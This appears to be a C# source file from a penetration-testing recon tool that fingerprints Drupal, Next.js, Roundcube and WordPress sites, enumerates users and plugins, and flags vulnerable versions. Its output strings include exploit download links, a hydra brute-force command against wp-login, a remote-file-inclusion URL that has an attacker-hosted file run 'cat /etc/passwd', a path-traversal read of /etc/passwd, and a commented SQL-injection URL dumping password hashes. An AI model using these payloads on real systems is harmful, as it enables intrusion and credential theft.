using System;
using System.Collections.Generic;
using System.IO;
using System.Linq;
using System.Net;
using System.Text.Json;
using System.Text.RegularExpressions;
using Reecon.Color;

namespace Reecon;

public class Web_Technologies
{
    private static readonly List<string> DetectedTechnologies = [];

    // TODO: Parse in HttpInfo instead of these sub params

    // Drupal
    public string DrupalChecks(string? pageText, string urlWithSlash)
    {
        if (DetectedTechnologies.Contains("Drupal"))
        {
            return "";
        }

        DetectedTechnologies.Add("Drupal");

        string toReturn = "- " + "Drupal detected".Recolor(Recolor.Orange) + Environment.NewLine;
        // TODO: Do these in-code
        toReturn += $"-- Possible Version Detection: curl -s {urlWithSlash}CHANGELOG.txt | grep -m2 \"\"" + Environment.NewLine;
        // Drupal before 7.58, 8.x before 8.3.9, 8.4.x before 8.4.6, and 8.5.x before 8.5.1
        // Drupalgeddon - https://nvd.nist.gov/vuln/detail/cve-2018-7600
        // 1, 2, 3 o_O
        toReturn += $"-- Possible Version Detection 2: curl -s {urlWithSlash} grep 'content=\"Drupal'" + Environment.NewLine;
        toReturn += $"-- Content Discovery: {urlWithSlash}node/1 (2,3,4,etc.)" + Environment.NewLine;
        toReturn += $"--- Run: droopescan scan drupal -u {urlWithSlash} (pipx install droopescan)" + Environment.NewLine;
        return toReturn;
    }

    // Next.js
    public string NextJsChecks(string? pageText, string urlWithSlash)
    {
        if (DetectedTechnologies.Contains("Next.js"))
        {
            return "";
        }

        DetectedTechnologies.Add("Next.js");

        string toReturn = "- " + "Next.js detected".Recolor(Recolor.Orange) + Environment.NewLine;

        // Get base URL
        Uri uri = new Uri(urlWithSlash);
        string baseUrl = uri.GetLeftPart(UriPartial.Authority) + "/";

        // JS: console.log(window.next.version)

        // Note: window.next={version:r.version,turbopack:!0,get router(){return r.router},emitter:r.emitter} in rare cases
        // ---> let V="16.2.6"
        // TODO: Investigate more instances of 16.2.6 and higher (Ref: blipix.pro)
        if (pageText != null)
        {
            // /_next/static/chunks/*.js
            // Also preventing *.json / *.js.map
            var chunkRegex = new Regex(
                @"/?_next/static/chunks/[^\s""'<>]+\.js(?:\?[^\s""'<>]*)?",
                RegexOptions.IgnoreCase | RegexOptions.Compiled
            );

            // Get all the unique ones
            List<string> jsChunks = chunkRegex.Matches(pageText)
                .Select(m => m.Value)
                .Distinct()
                .ToList();

            // Go through each, download them, and search for the version
            foreach (string jsChunk in jsChunks)
            {
                var jsDownload = Web.DownloadString($"{baseUrl}{jsChunk}");
                if (jsDownload.StatusCode == HttpStatusCode.OK)
                {
                    string jsString = jsDownload.Text;
                    if (jsString.Contains("window.next={version:\""))
                    {
                        string version = jsString.Remove(0, jsString.IndexOf("window.next={version:\"", StringComparison.Ordinal) + 22);
                        version = version.Substring(0, version.IndexOf('"'));
                        toReturn += $@"-- Version: {version}" + Environment.NewLine;

                        // https://www.dynatrace.com/news/blog/cve-2025-55182-react2shell-critical-vulnerability-what-it-is-and-what-to-do/
                        /* Upgrade Next.js to one of the following versions, or higher:

                           15.0.5
                           15.1.9
                           15.2.6
                           15.3.6
                           15.4.8
                           15.5.7
                           16.0.7
                         */
                        Version theVersion = Version.Parse(version);
                        if (
                            theVersion >= Version.Parse("15.0.0") && theVersion < Version.Parse("15.0.5") ||
                            theVersion >= Version.Parse("15.1.0") && theVersion < Version.Parse("15.1.9") ||
                            theVersion >= Version.Parse("15.2.0") && theVersion < Version.Parse("15.2.6") ||
                            theVersion >= Version.Parse("15.3.0") && theVersion < Version.Parse("15.3.6") ||
                            theVersion >= Version.Parse("15.4.0") && theVersion < Version.Parse("15.4.8") ||
                            theVersion >= Version.Parse("15.5.0") && theVersion < Version.Parse("15.5.7") ||
                            theVersion >= Version.Parse("16.0.0") && theVersion < Version.Parse("16.0.7")
                        )
                        {
                            toReturn += "--- " + "Vulnerable to React2Shell (CVE-2025-55182) - https://raw.githubusercontent.com/xalgord/React2Shell/refs/heads/master/react2shell.py".Recolor(Recolor.Red) + Environment.NewLine;
                            toReturn += "---- " + $"python3 react2shell.py -u {urlWithSlash}".Recolor(Recolor.Red) + Environment.NewLine;
                        }
                        else
                        {
                            toReturn += "--- Not vulnerable to React2Shell (CVE-2025-55182) :<" + Environment.NewLine;
                        }

                        // CVE-2026-94545
                        // site.com/api/og
                        // Vulnerable	Next.js 16.2.0 – 16.3.5 (Node runtime, sharp present), Satori >=0.0.27 <0.33.5
                        // Patched	Next.js 16.3.6 / Satori 0.33.5 or later
                        if (
                            theVersion >= Version.Parse("16.2.0") && theVersion <= Version.Parse("16.3.5")
                        )
                        {
                            toReturn += "--- " + "Vulnerable to CVE-2026-94545 - Check if /api/og exists, then Check https://github.com/EQSTLab/CVE-2026-94545".Recolor(Recolor.Red) + Environment.NewLine;
                        }

                        break;
                    }
                }
            }
        }

        return toReturn;
    }

    // Roundcube
    public string RoundcubeChecks(string? pageText, string urlWithSlash)
    {
        if (DetectedTechnologies.Contains("Roundcube"))
        {
            return "";
        }

        DetectedTechnologies.Add("Roundcube");

        string toReturn = "- " + $"Roundcube detected".Recolor(Recolor.Orange) + Environment.NewLine;
        if (pageText != null && pageText.Contains("rcmail.set_env"))
        {
            string rcMailVars = pageText.Remove(0, pageText.IndexOf("rcmail.set_env", StringComparison.Ordinal));
            rcMailVars = rcMailVars.Substring(0, rcMailVars.IndexOf("</script>", StringComparison.Ordinal));
            if (rcMailVars.Contains("rcversion"))
            {
                string rcMailVersion = rcMailVars.Remove(0, rcMailVars.IndexOf("rcversion", StringComparison.Ordinal) + 11);
                rcMailVersion = rcMailVersion.Substring(0, rcMailVersion.IndexOf(','));
                // Roundcube uses an integer format for versions: Major * 10000 + Minor * 100 + Patch.
                int rcVersion = int.Parse(rcMailVersion);
                int major = rcVersion / 10000;
                int minor = (rcVersion % 10000) / 100;
                int patch = rcVersion % 100;
                string rcMailVersionText = $"{major}.{minor}.{patch}";
                toReturn += "-- " + $"Version: {rcMailVersionText}".Recolor(Recolor.Orange) + Environment.NewLine;
                // https://nvd.nist.gov/vuln/detail/cve-2026-48842
                // Roundcube Webmail 1.6.x before 1.6.16 and 1.7.x before 1.7.1
                Version version = Version.Parse(rcMailVersionText);
                if ((version >= Version.Parse("1.6") && version < Version.Parse("1.6.16")) ||
                    (version >= Version.Parse("1.7") && version < Version.Parse("1.7.2")))
                {
                    toReturn += "--- " + "Vulnerable to CVE-2026-48842 (https://nvd.nist.gov/vuln/detail/cve-2026-48842)".Recolor(Recolor.Orange) + Environment.NewLine;
                    toReturn += "--- " + "Download: https://raw.githubusercontent.com/GODofExploit/exploit-arsenal/main/web-application/CVE-2026-48842/CVE-2026-48842.py".Recolor(Recolor.Orange) + Environment.NewLine;
                }
            }
        }

        return toReturn;
    }

    // Wordpress
    // TODO: /?rest_route=/ - REF: https://github.com/Chocapikk/wpprobe
    public string WordPressChecks(string? pageText, string urlWithSlash, string dns)
    {
        if (DetectedTechnologies.Contains("WordPress"))
        {
            return "";
        }

        DetectedTechnologies.Add("WordPress");

        string toReturn = "- " + "WordPress detected!".Recolor(Recolor.Orange) + Environment.NewLine;
        if (pageText == null)
        {
            return toReturn;
        }

        // Basic version check
        if (pageText.Contains("<meta name=\"generator\" content=\"WordPress "))
        {
            string wpVersion = pageText.Remove(0, pageText.IndexOf("<meta name=\"generator\" content=\"WordPress ", StringComparison.Ordinal));
            wpVersion = wpVersion.Remove(0, wpVersion.IndexOf("WordPress ", StringComparison.Ordinal) + "WordPress ".Length);
            wpVersion = wpVersion.Substring(0, wpVersion.IndexOf('"')).Trim();
            toReturn += "-- " + $"WordPress Version: {wpVersion}".Recolor(Recolor.Orange) + Environment.NewLine;
        }

        // Basic User Enumeration - Need to combine these two...
        // There's also /wordpress/?author=2 and so on which lists users not found in these
        List<string> wpUsers = [];
        var wpUserTestOne = Web.GetHttpInfo($"{urlWithSlash}wp-json/wp/v2/users");
        if (wpUserTestOne.StatusCode == HttpStatusCode.OK && wpUserTestOne.PageText != null)
        {
            var document = JsonDocument.Parse(wpUserTestOne.PageText);
            foreach (JsonElement element in document.RootElement.EnumerateArray())
            {
                string? wpUserName = element.GetProperty("name").GetString();
                string? wpUserSlug = element.GetProperty("slug").GetString();
                if (wpUserName != null && wpUserSlug != null && !wpUsers.Contains(wpUserName))
                {
                    wpUsers.Add(wpUserSlug);
                    toReturn += "-- " + $"Wordpress User Found: {wpUserName} (Username: {wpUserSlug})".Recolor(Recolor.Orange) + Environment.NewLine;
                }
            }
        }

        var wpUserTestTwo = Web.GetHttpInfo($"{urlWithSlash}index.php/wp-json/wp/v2/users");
        if (wpUserTestTwo.StatusCode == HttpStatusCode.OK && wpUserTestTwo.PageText != null)
        {
            JsonDocument document = JsonDocument.Parse(wpUserTestTwo.PageText);
            foreach (JsonElement element in document.RootElement.EnumerateArray())
            {
                string? wpUserName = element.GetProperty("name").GetString();
                string? wpUserSlug = element.GetProperty("slug").GetString();
                if (wpUserName != null && wpUserSlug != null && !wpUsers.Contains(wpUserName))
                {
                    wpUsers.Add(wpUserSlug);
                    toReturn += "-- " + $"Wordpress User Found: {wpUserName} (Username: {wpUserSlug})".Recolor(Recolor.Orange) + Environment.NewLine;
                }
            }
        }

        // List Plugins
        List<string> pluginList = new List<string>();
        
        // Load WordFence stuff
        string homePath = Environment.GetEnvironmentVariable("HOME") ?? ""; // On Linux - HOMEPATH on Windows - May add later.
        // Wordfence v3 requires an API key
        // We can use this in the meantime
        // https://github.com/Boreas37/onyx-db/raw/refs/heads/main/wordfence-latest.json.gz
        string wordfenceFileLocation = homePath + "/.local/share/reecon/wordfence.json";
        string wordfenceData = "";
        if (File.Exists(wordfenceFileLocation))
        {
            toReturn += "-- Local Wordfence Database Discovered - Database Loaded" + Environment.NewLine;
            wordfenceData = File.ReadAllText(wordfenceFileLocation);
        }

        // Unique bug case with certain formats - Include this to fix it (wpscan also bugs on it)
        pluginList.Add("*\",\"");
        
        // /?rest_route=/
        var restRoute = Web.GetHttpInfo($"{urlWithSlash}?rest_route=/");
        if (restRoute.StatusCode == HttpStatusCode.OK && restRoute.PageText != null)
        {
            JsonDocument document = JsonDocument.Parse(restRoute.PageText);
            // Exclude Core Wordpress things
            var corePattern = new Regex(@"^(wp/|wp-site-health|wp-block-editor|wp-abilities|oembed)", RegexOptions.Compiled);
            if (document.RootElement.TryGetProperty("namespaces", out JsonElement namespaces) && namespaces.ValueKind == JsonValueKind.Array)
            {
                var plugins = namespaces.EnumerateArray()
                    .Select(ns => ns.GetString())
                    .Where(ns => !string.IsNullOrEmpty(ns) && !corePattern.IsMatch(ns)) // select(...) | not
                    .Select(ns => ns!.Split('/')[0]) // split("/")[0]
                    .Distinct() // unique (-u)
                    .OrderBy(name => name) // sort
                    .ToList();

                foreach (var pluginName in plugins)
                {
                    pluginList.Add(pluginName);
                    toReturn += WordPress_ProcessPlugin(urlWithSlash, pluginName, wordfenceData);
                }
            }
        }

        // Normal Plugin Check
        if (pageText.Contains("/wp-content/plugins/"))
        {
            List<string> pluginSearcher = pageText.Split(["/wp-content/plugins/"], StringSplitOptions.None).ToList();

            // Fix some weird edge-cases
            pluginSearcher.RemoveAll(x => x.StartsWith('\'') || x.StartsWith('*') || x.StartsWith("<!DOCTYPE"));

            // If it contains a plugin, then splitting by the plugin string has the first item being the text before it
            foreach (string plugin in pluginSearcher)
            {
                string pluginName = plugin.Substring(0, plugin.IndexOf('/'));
                if (!pluginList.Contains(pluginName))
                {
                    pluginList.Add(pluginName);
                    toReturn += WordPress_ProcessPlugin(urlWithSlash, pluginName, wordfenceData);
                }
            }
        }

        // Check for public folders
        var contentDir = Web.GetHttpInfo($"{urlWithSlash}wp-content/");
        if (contentDir.StatusCode == HttpStatusCode.OK && contentDir.PageText?.Length != 0)
        {
            toReturn += "-- " + $"{urlWithSlash}wp-content/ is public".Recolor(Recolor.Orange) + Environment.NewLine;
        }

        var pluginsDir = Web.GetHttpInfo($"{urlWithSlash}wp-content/plugins/");
        if (pluginsDir.StatusCode == HttpStatusCode.OK && pluginsDir.PageText?.Length != 0)
        {
            toReturn += "-- " + $"{urlWithSlash}wp-content/plugins/ is public".Recolor(Recolor.Orange) + Environment.NewLine;
        }

        // And then return the general wpscan enum info
        toReturn += $"-- User Enumeration: wpscan --url {urlWithSlash} --enumerate u1-5" + Environment.NewLine;
        toReturn += $"-- Plugin Enumeration: wpscan --url {urlWithSlash} --enumerate p" + Environment.NewLine;
        toReturn += $"-- User + Plugin Enumeration: wpscan --url {urlWithSlash} --enumerate u1-5,p" + Environment.NewLine;
        toReturn += $"-- Aggressive Plugin Enumeration (Slow): wpscan --url {urlWithSlash} --plugins-detection aggressive" + Environment.NewLine;

        // Checking for wp-login.php
        var wplogin = Web.GetHttpInfo($"{urlWithSlash}wp-login.php");
        string wpLoginPath = "/blog/wp-login.php";
        if (wplogin.StatusCode == HttpStatusCode.OK && wplogin.PageText != null && wplogin.PageText.Contains("action=lostpassword"))
        {
            wpLoginPath = "/wp-login.php";
        }

        // More aggressive plugin detection
        // TODO: Add more

        // wpDiscuz
        // Can also be found by view-source of a specific page
        // Maybe find the first post, and enumerate all wp* ?
        var wpdiscuz = Web.GetHttpInfo($"{urlWithSlash}wp-content/plugins/wpdiscuz/readme.txt");
        if (wpdiscuz.StatusCode == HttpStatusCode.OK && wpdiscuz.PageText != null && wpdiscuz.PageText.Contains("wpDiscuz "))
        {
            toReturn += "-- wpDiscuz detected - Bug Reelix to update this.".Recolor(Recolor.Orange) + Environment.NewLine;
            string version = wpdiscuz.PageText.Remove(0, wpdiscuz.PageText.IndexOf("Stable tag: ", StringComparison.Ordinal) + 12);
            version = version.Split(Environment.NewLine)[0];
            toReturn += $"--- Location: {urlWithSlash}wp-content/plugins/wpdiscuz/readme.txt" + Environment.NewLine;
            toReturn += $"--- Version: {version}" + Environment.NewLine;
            toReturn += "--- If 7.0.4 -> https://www.exploit-db.com/raw/49967" + Environment.NewLine;
        }

        // simple-backup (Vuln plugin)
        var wpSimpleBackup = Web.GetHttpInfo($"{urlWithSlash}wp-content/plugins/simple-backup/readme.txt");
        if (wpSimpleBackup.StatusCode == HttpStatusCode.OK && wpSimpleBackup.PageText != null && wpSimpleBackup.PageText.Contains("Name: Simple Backup"))
        {
            toReturn += "-- " + "Wordpress Plugin Simple Backup Detected - Bug Reelix to update this.".Recolor(Recolor.Orange) + Environment.NewLine;
            toReturn += "--- https://packetstormsecurity.com/files/131919/WordPress-Simple-Backup-Plugin-Arbitrary-Download.html" + Environment.NewLine;
        }

        // wp-advanced-search - /wp-content/plugins/wp-advanced-search/
        // https://wpscan.com/vulnerability/2ddd6839-6bcb-4bb8-97e0-1516b8c2b99b/ - CVE-2024-9796
        // https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-wordpress-wp-advanced-search-sql-injection-3-3-6/ - CVE-2020-12104
        // < 3.3.9.2 
        // https://wordpress.ddev.site/wp-content/plugins/wp-advanced-search/class.inc/autocompletion/autocompletion-PHP5.5.php?q=admin&t=wp_users%20UNION%20SELECT%20user_pass%20FROM%20wp_users--&f=user_login&type=&e

        // Other: https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/{url-plugin-name}

        // Plugins done - Add a basic user brute force command
        toReturn += $"-- hydra -L users.txt -P passwords.txt {dns} http-post-form \"{wpLoginPath}:log=^USER^&pwd=^PASS^&wp-submit=Log In&testcookie=1:The password you entered for the username\" -I -t 50" + Environment.NewLine;
        return toReturn;
    }

    private string WordPress_ProcessPlugin(string urlWithSlash, string pluginName, string wordfenceData)
    {
        string toReturn = "";
        Version? pluginVersion = null;
        toReturn += "-- " + $"Plugin Found: {pluginName}".Recolor(Recolor.Orange) + Environment.NewLine;
        if (pluginName == "social-warfare")
        {
            toReturn += "--- " + "Possible Vulnerable Plugin Detected (Vuln if <= 3.5.2) - CVE-2019-9978".Recolor(Recolor.Orange) +
                        $" - {urlWithSlash}wp-admin/admin-post.php?swp_debug=load_options&swp_url=http://yourIPHere:5901/rce.txt" + Environment.NewLine;
            toReturn += "---- rce.txt: <pre>system('cat /etc/passwd')</pre>" + Environment.NewLine;
            toReturn += $"---- Verify Version: {urlWithSlash}wp-content/plugins/social-warfare/readme.txt - Scroll down to Changelog" + Environment.NewLine;
        }
        // html5-video-player-pro VS html5-video-player-pro-pro
        else if (pluginName.StartsWith("html5-video-player-pro"))
        {
            toReturn += "--- " + "Possible Vulnerable Plugin (HTML5 Video Player Pro) Detected (Vuln if < 2.5.25) - CVE-2024-1061".Recolor(Recolor.Orange) + Environment.NewLine;
        }
        else if (pluginName == "wp-with-spritz")
        {
            // Not even a CVE - Lame
            toReturn += "--- " + "Vulnerable Plugin Detected".Recolor(Recolor.Orange) + $" - {urlWithSlash}wp-content/plugins/wp-with-spritz/wp.spritz.content.filter.php?url=/etc/passwd" + Environment.NewLine;
        }
        else if (pluginName == "really-simple-ssl")
        {
            toReturn += "--- " + "Possible Vulnerable Plugin (Really Simple Security) Detected (Vuln if 9.0.0 -> 9.1.1.1) - CVE-2024-10924".Recolor(Recolor.Orange) + Environment.NewLine;
        }
        // buddyforms < 2.7.8
        // https://wpscan.com/vulnerability/a554091e-39d1-4e7e-bbcf-19b2a7b8e89f/

        // jsmol2wp < 1.08
        // CVE-2018-20463
        else
        {
            // I haven't set anything specific - Look for some versions
            string readmeLoc = $"{urlWithSlash}wp-content/plugins/{pluginName}/readme.txt";
            var pluginReadme = Web.GetHttpInfo(readmeLoc);
            if (pluginReadme.StatusCode == HttpStatusCode.OK && pluginReadme.PageText?.Length > 0)
            {
                toReturn += $"--- Plugin readme found: {readmeLoc}" + Environment.NewLine;
                if (pluginReadme.PageText.Contains("Stable tag: "))
                {
                    string pluginVersionText = pluginReadme.PageText.Remove(0, pluginReadme.PageText.IndexOf("Stable tag: ", StringComparison.Ordinal) + "Stable tag: ".Length);
                    pluginVersionText = pluginVersionText.Substring(0, pluginVersionText.IndexOf('\n')).Trim('\r').Trim();
                    pluginVersion = Version.Parse(pluginVersionText); // Used below
                    toReturn += "--- " + $"Plugin version: {pluginVersionText}".Recolor(Recolor.Orange) + Environment.NewLine;
                }
            }
            // Some use changelog.txt instead
            else
            {
                string changelogLoc = $"{urlWithSlash}wp-content/plugins/{pluginName}/changelog.txt";
                var changelogReadme = Web.GetHttpInfo(changelogLoc);
                if (changelogReadme.StatusCode == HttpStatusCode.OK)
                {
                    toReturn += $"--- Plugin changelog found: {changelogLoc}" + Environment.NewLine;
                    // Each is different, so can't really get anything useful
                }
            }
        }

        // TODO: Version Filtering if the version was detected above
        if (!String.IsNullOrWhiteSpace(wordfenceData))
        {
            bool foundEntry = false;
            using (JsonDocument document = JsonDocument.Parse(wordfenceData))
            {
                var root = document.RootElement;
                var entries = root.EnumerateObject();
                // Limit by Software
                bool wordfenceHeaderShown = false;
                foreach (JsonProperty entryItem in entries)
                {
                    entryItem.Value.TryGetProperty("software", out JsonElement entrySoftware);
                    var softwareEntries = entrySoftware.EnumerateArray();
                    foreach (JsonElement softwareItem in softwareEntries)
                    {
                        if (softwareItem.TryGetProperty("slug", out JsonElement softwareSlug) && softwareSlug.GetString() == pluginName)
                        {
                            foundEntry = true;
                            string? title = entryItem.Value.GetProperty("title").GetString();
                            string? description = entryItem.Value.GetProperty("description").GetString();
                            string? cve = entryItem.Value.GetProperty("cve").GetString();
                            bool isVuln = true;
                            if (entryItem.Value.TryGetProperty("software", out _))
                            {
                                JsonProperty affectedVersions = entryItem.Value.GetProperty("software").EnumerateArray().First().GetProperty("affected_versions").EnumerateObject().First();
                                Version.TryParse(affectedVersions.Value.GetProperty("from_version").GetString(), out Version? fromVersion);
                                Version.TryParse(affectedVersions.Value.GetProperty("to_version").GetString(), out Version? toVersion);
                                // If it's invalid - Include it. If the data is wrong - They can decide, or maybe I can debug later.
                                fromVersion = fromVersion == null ? Version.Parse("0.0.0") : fromVersion;
                                toVersion = toVersion == null ? Version.Parse("999.999.999") : toVersion;
                                /*
                                Debugging
                                toReturn += $"---- FromVersion: {fromVersion}";
                                toReturn += $"---- ToVersion: {toVersion}";
                                */
                                if (pluginVersion != null)
                                {
                                    if (pluginVersion > toVersion || pluginVersion < fromVersion)
                                    {
                                        isVuln = false;
                                    }
                                }
                                else
                                {
                                    isVuln = true; // No idea - Just return it
                                }
                            }
                            else
                            {
                                toReturn += $"---- software cannot TryGetProperty";
                            }

                            if (isVuln)
                            {
                                if (!wordfenceHeaderShown)
                                {
                                    toReturn += "--- " + "Wordfence Entry Found".Recolor(Recolor.Orange) + Environment.NewLine;
                                    wordfenceHeaderShown = true;
                                }

                                toReturn += "---- " + $"Title: {cve} - {title}" + Environment.NewLine;
                                toReturn += "---- " + $"Description: {description}" + Environment.NewLine;
                            }
                        }
                    }
                }
            }

            if (!foundEntry)
            {
                toReturn += $"--- No Wordfence Entry Found for {pluginName} - Probably not vulnerable." + Environment.NewLine;
            }
        }
        return toReturn;
    }
}